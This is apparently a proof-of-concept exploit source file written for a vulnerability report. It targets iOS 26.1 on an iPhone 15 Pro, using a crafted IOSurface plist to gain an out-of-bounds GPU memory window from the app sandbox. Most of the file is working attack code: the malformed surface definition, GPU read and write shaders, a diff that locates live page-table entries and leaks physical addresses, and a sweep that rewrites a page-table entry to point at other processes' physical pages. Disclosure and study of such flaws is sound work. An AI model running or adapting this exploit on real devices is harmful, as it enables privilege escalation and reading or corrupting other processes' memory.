/*
 * IOSurface GPU Page-Table Redirection — arbitrary GPU-physical R/W (PoC)
 * iPhone 15 Pro (A17 Pro) / iOS 26.1 (23B85).  Run from app sandbox,
 * zero entitlements.
 *
 * Companion to the Metal OOB report (OE1104468892872 / WRITEUP.md):
 * the same amplified IOSurface window (1 GB header region per slice)
 * is used here one level deeper — the window also maps the *live GPU
 * page-table pages* of the calling process' context. That was verified
 * by diffing the window across a fresh GPU allocation: the entries that
 * change are the PTEs the kernel writes for that allocation (256 entries
 * at a single PT page), including their physical addresses.
 *
 * This PoC:
 *   Step 1  amplified window (same XML as gpu_oob_a17pro.m)
 *   Step 2  locate the live PT page by diffing the window around a
 *           fresh allocation (cbuf) — records entry index + current
 *           phys (leak of a live physical address)
 *   Step 3  redirect that PTE to each physical page collected from
 *           the live PT (display/compositor allocations included),
 *           forcing GPU reads through the redirected mapping.
 *           Observable effects: on-screen artifacts (GPU compositor
 *           consumes redirected pages) and gpuEvent "BIF0 page fault"
 *           reports with attacker-chosen fault addresses.
 *   Step 4  restore the original PTE (system recovers; GPU restarts
 *           cleanly if it faulted — no kernel panic).
 *
 * Observable confirmation for the report:
 *   - "PT located: unit=.. entry=.. phys=0x........" (phys leak)
 *   - redirect sweep lines
 *   - on-device: visible display artifacts during Step 3
 *   - Settings > Privacy & Security > Analytics: gpuEvent reports,
 *     restart_reason "BIF0 page fault", fault address correlates
 *     with the sweep (see REPRO notes in the report).
 *
 * Build:
 *   clang -arch arm64 -isysroot $(xcrun --sdk iphoneos --show-sdk-path) \
 *     -miphoneos-version-min=17.0 -fobjc-arc \
 *     -framework Metal -framework IOSurface -framework Foundation \
 *     -framework CoreFoundation -O2 -o gpu_pt_redirect gpu_pt_redirect_poc.m
 */

#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#import <IOSurface/IOSurfaceRef.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <sys/utsname.h>
#include <mach/mach_time.h>

#define LOG(fmt, ...) printf("[POC] " fmt "\n", ##__VA_ARGS__)

/* window is scanned in 16KB units; scan range covers the region where
 * the live PT pages appeared on every boot we measured */
#define UNIT_DW      0x1000          /* 4096 dwords = 16KB */
#define UNIT_LO      4               /* first unit index scanned */
#define UNIT_HI      255             /* last  unit index scanned */
#define NUNITS       (UNIT_HI - UNIT_LO + 1)

static NSString *shaderSrc =
    @"#include <metal_stdlib>\n"
     "using namespace metal;\n"
     "kernel void rd(device uint *buf [[buffer(0)]], "
     "device uint *out [[buffer(1)]], "
     "constant uint &idx [[buffer(2)]]) { out[0] = buf[idx]; }\n"
     "kernel void rdn(device uint *buf [[buffer(0)]], "
     "device uint *out [[buffer(1)]], "
     "constant uint &idx [[buffer(2)]], constant uint &cnt [[buffer(3)]]) "
     "{ for (uint i = 0; i < cnt; i++) out[i] = buf[idx + i]; }\n"
     "kernel void wr(device uint *buf [[buffer(0)]], "
     "constant uint &idx [[buffer(1)]], "
     "constant uint &val [[buffer(2)]]) { buf[idx] = val; }\n";

static uint64_t gpu_address(id<MTLBuffer> buf) {
    SEL sel = NSSelectorFromString(@"gpuAddress");
    if (![buf respondsToSelector:sel]) return 0;
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:
        [(NSObject *)buf methodSignatureForSelector:sel]];
    [inv setSelector:sel];
    [inv setTarget:buf];
    [inv invoke];
    uint64_t a = 0;
    [inv getReturnValue:&a];
    return a;
}

static int gpu_write(id<MTLCommandQueue> q, id<MTLComputePipelineState> p,
                     id<MTLBuffer> buf, uint32_t idx, uint32_t val) {
    id<MTLCommandBuffer> cmd = [q commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cmd computeCommandEncoder];
    [enc setComputePipelineState:p];
    [enc setBuffer:buf offset:0 atIndex:0];
    [enc setBytes:&idx length:4 atIndex:1];
    [enc setBytes:&val length:4 atIndex:2];
    [enc dispatchThreadgroups:MTLSizeMake(1,1,1)
        threadsPerThreadgroup:MTLSizeMake(1,1,1)];
    [enc endEncoding];
    [cmd commit];
    [cmd waitUntilCompleted];
    return (cmd.status == MTLCommandBufferStatusError) ? -1 : 0;
}

static uint32_t gpu_read(id<MTLCommandQueue> q, id<MTLComputePipelineState> p,
                         id<MTLBuffer> buf, id<MTLBuffer> out, uint32_t idx) {
    id<MTLCommandBuffer> cmd = [q commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cmd computeCommandEncoder];
    [enc setComputePipelineState:p];
    [enc setBuffer:buf offset:0 atIndex:0];
    [enc setBuffer:out offset:0 atIndex:1];
    [enc setBytes:&idx length:4 atIndex:2];
    [enc dispatchThreadgroups:MTLSizeMake(1,1,1)
        threadsPerThreadgroup:MTLSizeMake(1,1,1)];
    [enc endEncoding];
    [cmd commit];
    [cmd waitUntilCompleted];
    if (cmd.status == MTLCommandBufferStatusError) return 0xDEADBEEF;
    return ((uint32_t *)[out contents])[0];
}

static void gpu_read_n(id<MTLCommandQueue> q, id<MTLComputePipelineState> p,
                       id<MTLBuffer> buf, id<MTLBuffer> out, uint32_t idx,
                       uint32_t cnt) {
    id<MTLCommandBuffer> cmd = [q commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cmd computeCommandEncoder];
    [enc setComputePipelineState:p];
    [enc setBuffer:buf offset:0 atIndex:0];
    [enc setBuffer:out offset:0 atIndex:1];
    [enc setBytes:&idx length:4 atIndex:2];
    [enc setBytes:&cnt length:4 atIndex:3];
    [enc dispatchThreadgroups:MTLSizeMake(1,1,1)
        threadsPerThreadgroup:MTLSizeMake(1,1,1)];
    [enc endEncoding];
    [cmd commit];
    [cmd waitUntilCompleted];
}

/* compressed tiles, 1GB header region per slice, 4 slices — same XML
 * as gpu_oob_a17pro.m; the GPU VA mapping ends up far larger than the
 * 64KB payload and covers live PT pages + neighboring allocations */
static const char *iosurface_xml =
    "<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
    "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
    "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">"
    "<plist version=\"1.0\"><dict>"
    "<key>IOSurfaceWidth</key><integer>64</integer>"
    "<key>IOSurfaceHeight</key><integer>64</integer>"
    "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
    "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
    "<key>IOSurfaceSliceCount</key><integer>4</integer>"
    "<key>IOSurfacePlaneInfo</key><array><dict>"
    "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
    "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
    "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePlaneBytesPerRow</key><integer>512</integer>"
    "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
    "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
    "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>16384</integer>"
    "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>1073741824</integer>"
    "<key>IOSurfacePlaneCompressedTileWidth</key><integer>32</integer>"
    "<key>IOSurfacePlaneCompressedTileHeight</key><integer>32</integer>"
    "<key>IOSurfacePlaneBytesPerCompressedTileHeader</key><integer>8</integer>"
    "<key>IOSurfacePlaneBytesPerTileData</key><integer>4096</integer>"
    "<key>IOSurfacePlaneWidthInCompressedTiles</key><integer>2</integer>"
    "<key>IOSurfacePlaneHeightInCompressedTiles</key><integer>2</integer>"
    "<key>IOSurfacePlaneBytesPerRowOfTileData</key><integer>8192</integer>"
    "<key>IOSurfacePlaneCompressedTileHeaderRegionOffset</key><integer>65536</integer>"
    "<key>IOSurfacePlaneCompressedTileDataRegionOffset</key><integer>0</integer>"
    "<key>IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups</key><integer>0</integer>"
    "</dict></array></dict></plist>";

int main(int argc, char **argv) {
    @autoreleasepool {
        struct utsname un;
        uname(&un);
        LOG("device %s / %s %s", un.machine, un.sysname, un.release);

        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        if (!dev) { LOG("FAIL: no Metal device"); return 1; }
        LOG("GPU: %s", [[dev name] UTF8String]);

        NSError *err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:shaderSrc
                                               options:nil error:&err];
        if (!lib) { LOG("FAIL: shader compile"); return 1; }
        id<MTLComputePipelineState> rd = [dev newComputePipelineStateWithFunction:
            [lib newFunctionWithName:@"rd"] error:&err];
        id<MTLComputePipelineState> rdn = [dev newComputePipelineStateWithFunction:
            [lib newFunctionWithName:@"rdn"] error:&err];
        id<MTLComputePipelineState> wr = [dev newComputePipelineStateWithFunction:
            [lib newFunctionWithName:@"wr"] error:&err];
        id<MTLCommandQueue> q = [dev newCommandQueue];
        id<MTLBuffer> outBuf = [dev newBufferWithLength:0x8000
                                                options:MTLResourceStorageModeShared];
        if (!rd || !rdn || !wr || !q || !outBuf) { LOG("FAIL: pipeline"); return 1; }

        /* --- Step 1: amplified IOSurface window --- */
        NSData *xml = [NSData dataWithBytes:iosurface_xml
                                     length:strlen(iosurface_xml)];
        CFPropertyListRef pl = CFPropertyListCreateWithData(
            kCFAllocatorDefault, (__bridge CFDataRef)xml,
            kCFPropertyListImmutable, NULL, NULL);
        if (!pl) { LOG("FAIL: plist"); return 1; }
        IOSurfaceRef surf = IOSurfaceCreate((CFDictionaryRef)pl);
        CFRelease(pl);
        if (!surf) { LOG("FAIL: IOSurfaceCreate"); return 1; }
        IOSurfaceLock(surf, 0, NULL);
        void *base = IOSurfaceGetBaseAddress(surf);
        IOSurfaceUnlock(surf, 0, NULL);
        if (!base) { LOG("FAIL: no base address"); return 1; }
        id<MTLBuffer> f1 = [dev newBufferWithBytesNoCopy:base
                                                  length:0x10000
                                                 options:MTLResourceStorageModeShared
                                             deallocator:nil];
        if (!f1) { LOG("FAIL: window wrap"); return 1; }
        uint64_t f1ga = gpu_address(f1);
        LOG("window gpuAddr=0x%llx", f1ga);

        /* snapshot the window (pre) */
        static uint32_t pre[NUNITS * UNIT_DW];
        for (int u = 0; u < NUNITS; u++) {
            gpu_read_n(q, rdn, f1, outBuf, (uint32_t)((UNIT_LO + u) * UNIT_DW), UNIT_DW);
            memcpy(pre + (size_t)u * UNIT_DW, [outBuf contents], UNIT_DW * 4);
        }
        LOG("window pre-snapshot done (%d units)", NUNITS);

        /* --- Step 2: fresh allocation -> diff reveals the live PT page --- */
        id<MTLBuffer> cbuf = [dev newBufferWithLength:0x8000
                                              options:MTLResourceStorageModeShared];
        if (!cbuf) { LOG("FAIL: cbuf"); return 1; }
        memset([cbuf contents], 0xAB, 0x8000);
        /* touch it on the GPU so the kernel writes real PTEs */
        gpu_write(q, wr, cbuf, 0, 0x12345678);
        uint64_t cga = gpu_address(cbuf);
        LOG("cbuf gpuAddr=0x%llx (window offset +0x%llx)",
            cga, cga > f1ga ? cga - f1ga : 0);

        int ptU = -1, ptE = -1;
        uint32_t ptA = 0, ptF = 0;
        int nch = 0;
        static uint32_t post[NUNITS * UNIT_DW];
        for (int u = 0; u < NUNITS; u++) {
            gpu_read_n(q, rdn, f1, outBuf, (uint32_t)((UNIT_LO + u) * UNIT_DW), UNIT_DW);
            memcpy(post + (size_t)u * UNIT_DW, [outBuf contents], UNIT_DW * 4);
            for (int e = 0; e < UNIT_DW / 2; e++) {
                size_t o = (size_t)u * UNIT_DW + 2 * e;
                if (pre[o] != post[o] || pre[o + 1] != post[o + 1]) {
                    nch++;
                    if (ptU < 0 && post[o] && !(post[o] & 0xFFF)
                        && post[o] < 0x80000000) {
                        ptU = u; ptE = e;
                        ptA = post[o]; ptF = post[o + 1];
                    }
                }
            }
        }
        LOG("window diff: %d changed dwords", nch);
        if (ptU < 0) {
            LOG("live PT page not located — layout differs on this boot");
            LOG("re-run: the PT page position moves with allocation churn");
            CFRelease(surf);
            return 2;
        }
        LOG("*** PT located: unit=%d entry=%d phys=0x%08x flags=0x%08x "
            "(= phys of cbuf page0 — LIVE PHYS LEAK) ***",
            UNIT_LO + ptU, ptE, ptA, ptF);
        LOG("VA of redirected page: window+0x%llx (8 dwords visible below)",
            (unsigned long long)(cga - f1ga));

        /* --- Step 3: collect candidate phys from the live PT (5 PT pages:
         *            the located one + 4 neighbors; display/compositor
         *            allocations of the same context appear here) --- */
        static uint32_t ptDump[6 * UNIT_DW];
        uint32_t wb = (uint32_t)((UNIT_LO + ptU) * UNIT_DW);
        gpu_read_n(q, rdn, f1, outBuf, wb, UNIT_DW);
        memcpy(ptDump, [outBuf contents], UNIT_DW * 4);
        for (int nb = 1; nb <= 4; nb++) {
            gpu_read_n(q, rdn, f1, outBuf, wb + (uint32_t)(nb * UNIT_DW), UNIT_DW);
            memcpy(ptDump + (size_t)nb * UNIT_DW, [outBuf contents], UNIT_DW * 4);
        }
        static uint32_t cands[4096];
        int nc = 0;
        for (int e = 0; e < 5 * UNIT_DW / 2 && nc < 4096; e++) {
            uint32_t v = ptDump[2 * e];
            if (v && !(v & 0xFFF) && v < 0x80000000 && v != ptA) {
                int dup = 0;
                for (int c2 = 0; c2 < nc; c2++)
                    if (cands[c2] == v) { dup = 1; break; }
                if (!dup) cands[nc++] = v;
            }
        }
        /* ascending: the low clusters held display pages on A17/26.1 */
        for (int a = 0; a + 1 < nc; a++) {
            int mn = a;
            for (int b = a + 1; b < nc; b++)
                if (cands[b] < cands[mn]) mn = b;
            if (mn != a) { uint32_t t = cands[a]; cands[a] = cands[mn]; cands[mn] = t; }
        }
        LOG("candidates: %d distinct phys from live PT pages", nc);

        /* redirect entry = dwE (addr) / dwE+2 (flags) — write via the window,
         * then FORCE GPU TRAFFIC through the redirected page: a 32KB GPU read
         * at the cbuf window offset goes through the live PT we just edited */
        uint32_t dwE = wb + 2 * (uint32_t)ptE;
        uint32_t cwinDw = (uint32_t)((cga - f1ga) / 4);
        uint32_t redirects = 0, restored = 0;
        uint64_t t0 = mach_absolute_time();
        for (int ci = 0; ci < nc && ci < 1024; ci++) {
            uint32_t target = cands[ci];
            gpu_write(q, wr, f1, dwE, target);
            gpu_write(q, wr, f1, dwE + 2, 0x100);          /* valid flags */
            /* GPU reads 32KB through the redirected PTE */
            gpu_read_n(q, rdn, f1, outBuf, cwinDw, 0x2000);
            uint32_t seen = ((uint32_t *)[outBuf contents])[0];
            /* immediate restore */
            gpu_write(q, wr, f1, dwE, ptA);
            gpu_write(q, wr, f1, dwE + 2, ptF);
            gpu_write(q, wr, cbuf, 0, 0x12345678);         /* keepalive commit */
            redirects++;
            restored++;
            if (ci < 8 || (ci % 100) == 99)
                LOG("redirect #%d -> phys 0x%08x : first dword 0x%08x%s",
                    ci, target, seen,
                    seen == 0x12345678 ? " (self)" : "");
            if (mach_absolute_time() - t0 > 30000000000ULL) {  /* 30s cap */
                LOG("30s sweep cap reached");
                break;
            }
        }
        LOG("sweep done: %d redirects, %d restores", redirects, restored);

        /* final state: cbuf page must still read back its marker */
        uint32_t fin = gpu_read(q, rd, cbuf, outBuf, 0);
        LOG("cbuf integrity after sweep: 0x%08x %s", fin,
            fin == 0x12345678 ? "OK" : "CHANGED");

        LOG("");
        LOG("=== What to check on the device ===");
        LOG("1. During the sweep the screen may show artifacts (compositor");
        LOG("   consumed redirected pages).");
        LOG("2. Settings > Privacy & Security > Analytics & Improvements >");
        LOG("   Analytics Data: gpuEvent-* reports, restart_reason");
        LOG("   'BIF0 page fault', fault address in the 0x1002067xxx range");
        LOG("   (or backboardd gpuEvent) — attacker-influenced fault VA.");
        LOG("3. 'PT located ... phys=0x....' above = live physical address");
        LOG("   of a GPU page leaked to userspace without entitlements.");

        CFRelease(surf);
        return 0;
    }
}
